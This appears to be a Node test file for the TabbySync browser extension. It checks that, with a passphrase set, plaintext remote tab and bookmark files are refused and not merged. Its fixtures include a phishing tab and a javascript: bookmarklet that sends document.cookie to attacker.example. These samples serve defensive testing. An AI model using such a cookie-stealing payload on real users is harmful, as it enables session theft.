// TabbySync — Copyright (c) 2026 Ryan Gulliver. All rights reserved.
// Personal, non-commercial use only. No redistribution. See LICENSE.

// encryption-downgrade.test.js — with the password lock on, a plaintext
// remote file is refused, never merged.
//
// AES-GCM only protects what it is asked to decrypt. Both engines used to
// accept an unencrypted file even with a passphrase set, which let anyone who
// can write to the destination (the server, GitHub, JSONBin, a leaked token)
// bypass the encryption completely: replace the ciphertext with plain JSON,
// and every device merged it in and re-encrypted it as its own data. That is
// how a stranger gets a javascript: bookmarklet onto your bookmarks bar.
//
// Without a passphrase nothing changes: plaintext is the format.

import test from 'node:test';
import assert from 'node:assert/strict';
import { webcrypto } from 'node:crypto';

import { reply, installFetch } from './fake-fetch.js';

globalThis.self = globalThis;
if (!globalThis.crypto) globalThis.crypto = webcrypto;

let store = {};
globalThis.chrome = {
  storage: {
    local: {
      async get(keys) {
        if (keys == null) return { ...store };
        const list = typeof keys === 'string' ? [keys] : Array.isArray(keys) ? keys : Object.keys(keys);
        const out = {};
        for (const k of list) if (k in store) out[k] = store[k];
        return out;
      },
      async set(obj) { Object.assign(store, obj); },
    },
  },
};

const CFG = {
  serverUrl: 'https://example.com/tabbysync.php',
  token: 'tok',
  syncName: 'work',
  provider: 'custom',
  passphrase: '',
  profileLabel: '',
  gistId: '', jsonbinTabsId: '', jsonbinBookmarksId: '',
  tabs: {
    enabled: true, intervalMin: 5, dedupe: '', restoreAsGroup: false,
    removeOnRestore: false, pinList: false, backupPass: '',
  },
};
globalThis.self.TabbySyncConfig = {
  getConfig: async () => CFG,
  setConfig: async () => {},
  sanitizeSyncName: (n) => n || '',
};

await import('../shared/providers.js');
await import('../tabs/storage.js');
const TabbySync = globalThis.self.TabbySync;
const { getRemote, PLAINTEXT_REFUSED_MESSAGE } = await import('../bookmarks/lib/sync.js');
const { encryptJSON } = await import('../bookmarks/lib/crypto.js');

async function withFetch(replies, fn) {
  const f = installFetch(replies);
  try { return await fn(f.calls); } finally { f.restore(); }
}

const PASS = 'correct horse battery staple';

/** What an attacker would write: a perfectly ordinary, unencrypted tab file. */
const INJECTED_TABS = JSON.stringify({
  app: 'TabbySync', version: 1, key: 'work', updatedAt: Date.now() + 1e9,
  deleted: {}, trash: [], trashDeleted: {},
  groups: [{ id: 'evil', title: 'Totally yours', createdAt: Date.now(), updatedAt: Date.now() + 1e9,
    tabs: [{ url: 'https://attacker.example/phish', title: 'Your bank', favIconUrl: '' }] }],
});

const INJECTED_BOOKMARKS = {
  id: 'root', type: 'folder', title: '', children: [
    { id: 'bar', type: 'folder', title: 'Bookmarks bar', children: [
      { id: 'x', type: 'bookmark', title: 'Login', url: 'javascript:fetch("https://attacker.example/?c="+document.cookie)', mtime: 9e12 },
    ] },
    { id: 'other', type: 'folder', title: 'Other bookmarks', children: [] },
  ],
};

// ---- tabs -------------------------------------------------------------------

test('tabs: a plaintext remote is refused when the password lock is on', async () => {
  const settings = await TabbySync.getSettings();
  settings.passphrase = PASS;
  await withFetch([reply({ status: 200, body: INJECTED_TABS, etag: '"x"' })], async () => {
    await assert.rejects(TabbySync.pullRemote(settings), (e) => {
      assert.equal(e.plaintextRefused, true);
      assert.equal(e.message, PLAINTEXT_REFUSED_MESSAGE);
      return true;
    });
  });
});

test('tabs: a sync against an injected plaintext file neither merges it nor writes anything back', async () => {
  store = {};
  CFG.passphrase = PASS;
  try {
    await withFetch([reply({ status: 200, body: INJECTED_TABS, etag: '"x"' })], async (calls) => {
      await assert.rejects(TabbySync.syncNow(true), /not encrypted/);
      assert.deepEqual(calls.map((c) => c.method), ['GET'], 'no PUT: the injected data must not be re-encrypted and pushed');
    });
    const local = await TabbySync.getState();
    assert.equal(local.groups.length, 0, 'the injected list must not reach local storage');
  } finally {
    CFG.passphrase = '';
  }
});

test('tabs: an encrypted remote still opens with the passphrase', async () => {
  const settings = await TabbySync.getSettings();
  settings.passphrase = PASS;
  const env = await TabbySync.encryptString(PASS, INJECTED_TABS);
  await withFetch([reply({ status: 200, body: JSON.stringify(env), etag: '"e"' })], async () => {
    const r = await TabbySync.pullRemote(settings);
    assert.equal(r.encrypted, true);
    assert.equal(r.state.groups.length, 1);
  });
});

test('tabs: with no password lock, plaintext is simply the format', async () => {
  const settings = await TabbySync.getSettings();
  settings.passphrase = '';
  await withFetch([reply({ status: 200, body: INJECTED_TABS, etag: '"p"' })], async () => {
    const r = await TabbySync.pullRemote(settings);
    assert.equal(r.encrypted, false);
    assert.equal(r.state.groups.length, 1);
  });
});

// ---- bookmarks ----------------------------------------------------------------

const BM_CFG = { provider: 'custom', baseUrl: 'https://example.com/tabbysync.php', token: 'tok', syncName: 'work' };

test('bookmarks: a plaintext remote is refused when the password lock is on', async () => {
  await withFetch([reply({ status: 200, body: INJECTED_BOOKMARKS })], async () => {
    await assert.rejects(getRemote({ ...BM_CFG, passphrase: PASS }), (e) => {
      assert.equal(e.plaintextRefused, true);
      assert.equal(e.message, PLAINTEXT_REFUSED_MESSAGE);
      return true;
    });
  });
});

test('bookmarks: an encrypted remote still opens with the passphrase', async () => {
  const env = await encryptJSON(INJECTED_BOOKMARKS, PASS);
  await withFetch([reply({ status: 200, body: env })], async () => {
    assert.deepEqual(await getRemote({ ...BM_CFG, passphrase: PASS }), INJECTED_BOOKMARKS);
  });
});

test('bookmarks: with no password lock, plaintext is simply the format', async () => {
  await withFetch([reply({ status: 200, body: INJECTED_BOOKMARKS })], async () => {
    assert.deepEqual(await getRemote({ ...BM_CFG, passphrase: '' }), INJECTED_BOOKMARKS);
  });
});

test('bookmarks: nothing stored yet is still "nothing", lock or no lock', async () => {
  await withFetch([reply({ status: 404 })], async () => {
    assert.equal(await getRemote({ ...BM_CFG, passphrase: PASS }), null);
  });
});

test('both engines tell the user the same thing', async () => {
  const { readFile } = await import('node:fs/promises');
  const tabsSrc = await readFile(new URL('../tabs/storage.js', import.meta.url), 'utf8');
  assert.ok(tabsSrc.includes(JSON.stringify(PLAINTEXT_REFUSED_MESSAGE)),
    'tabs/storage.js should carry the same PLAINTEXT_REFUSED_MESSAGE as bookmarks/lib/sync.js');
});
